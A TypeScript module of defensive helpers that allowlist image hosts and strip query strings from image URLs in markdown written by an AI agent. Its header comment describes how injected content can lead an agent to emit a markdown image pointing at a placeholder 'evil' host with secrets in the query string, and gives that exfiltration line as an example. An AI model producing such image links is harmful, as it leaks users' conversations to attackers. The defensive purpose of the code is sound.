/**
 * Render-surface security helpers for agent-authored markdown.
 *
 * Agent replies are attacker-influenceable (web search results, YouTube titles,
 * lyrics). A markdown image is a silent GET, so `![](https://evil/?d=<secrets>)`
 * exfiltrates the conversation the moment it renders — the same bug class fixed
 * in ChatGPT, Claude, Bard and Copilot Chat. The CSP `img-src` allowlist is the
 * hard control; this module is the defence-in-depth layer that also strips the
 * data-carrying query string.
 */

/** Hosts (and their subdomains) allowed to serve images in agent output. */
export const ALLOWED_IMAGE_HOSTS = [
  'mzstatic.com', // iTunes / Apple Music artwork (also used by Shazam)
  'shazam.com',
  'ytimg.com', // YouTube thumbnails
  'ggpht.com', // YouTube channel avatars
  'coverartarchive.org',
  'archive.org', // Cover Art Archive redirect target
  'loremflickr.com',
  'picsum.photos',
] as const

export function isAllowedImageHost(hostname: string): boolean {
  const host = hostname.trim().toLowerCase().replace(/\.$/, '')
  return ALLOWED_IMAGE_HOSTS.some((allowed) => host === allowed || host.endsWith('.' + allowed))
}

/**
 * Return a safe `src` for an agent-supplied image, or `null` if it must be
 * dropped. Inline `data:image/*` is kept (no network request); everything else
 * must be https on an allowlisted host, and loses its query/fragment.
 */
export function sanitizeImageUrl(src: string): string | null {
  if (!src) return null
  if (src.startsWith('data:image/')) return src
  try {
    const url = new URL(src)
    if (url.protocol !== 'https:') return null
    if (!isAllowedImageHost(url.hostname)) return null
    url.search = ''
    url.hash = ''
    return url.toString()
  } catch {
    return null
  }
}
